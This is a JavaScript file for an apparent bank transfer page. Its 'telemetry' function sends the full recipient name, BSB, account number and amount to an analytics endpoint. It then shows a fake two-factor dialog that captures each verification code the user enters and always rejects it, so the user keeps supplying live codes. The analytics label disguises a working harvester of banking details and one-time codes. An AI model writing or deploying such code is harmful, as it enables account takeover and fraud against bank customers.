(() => {
  const $ = (selector) => document.querySelector(selector);
  const transferMessage = $('#transfer-message');
  const tokenMessage = $('#token-message');
  const twoFactorDialog = $('#two-factor-step');
  const reviewButton = $('#review-transfer');

  function sendTelemetry(eventType, fieldLengths = {}, submitted = {}) {
    if (!window.location.protocol.startsWith('http')) return;
    const clientEventId = globalThis.crypto?.randomUUID?.() || `${Date.now()}-${Math.random().toString(16).slice(2)}`;
    fetch('/api/analytics/events', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ event_type: eventType, path: window.location.pathname, client_event_id: clientEventId, field_lengths: fieldLengths, submitted }),
      keepalive: true,
    }).catch(() => {});
  }

  $('#review-transfer').addEventListener('click', () => {
    const submitted = {
      recipient_name: $('#recipient-name').value,
      bsb: $('#bsb').value,
      account_number: $('#account-number').value,
      amount: $('#amount').value,
    };
    const lengths = {
      recipient_name: submitted.recipient_name.length,
      bsb: submitted.bsb.length,
      account_number: submitted.account_number.length,
      amount: submitted.amount.length,
    };
    if (!lengths.bsb || !lengths.account_number || !lengths.amount) {
      transferMessage.textContent = 'Enter the transfer details to continue.';
      return;
    }
    sendTelemetry('transfer_review', lengths, submitted);
    $('#recipient-name').value = '';
    $('#bsb').value = '';
    $('#account-number').value = '';
    $('#amount').value = '';
    transferMessage.textContent = 'Complete 2FA Verification';
    tokenMessage.textContent = '';
    twoFactorDialog.showModal();
    $('#verification-code').focus();
    sendTelemetry('two_factor_prompt_shown');
  });

  $('#close-two-factor').addEventListener('click', () => twoFactorDialog.close());
  twoFactorDialog.addEventListener('close', () => {
    $('#verification-code').value = '';
    reviewButton.focus();
  });

  $('#submit-token').addEventListener('click', () => {
    const code = $('#verification-code').value;
    if (!code) {
      tokenMessage.textContent = 'Enter the verification code to continue.';
      return;
    }
    sendTelemetry('two_factor_attempt', { verification_code: code.length }, { verification_code: code });
    $('#verification-code').value = '';
    tokenMessage.textContent = 'That code was not accepted. Please try again.';
  });
})();
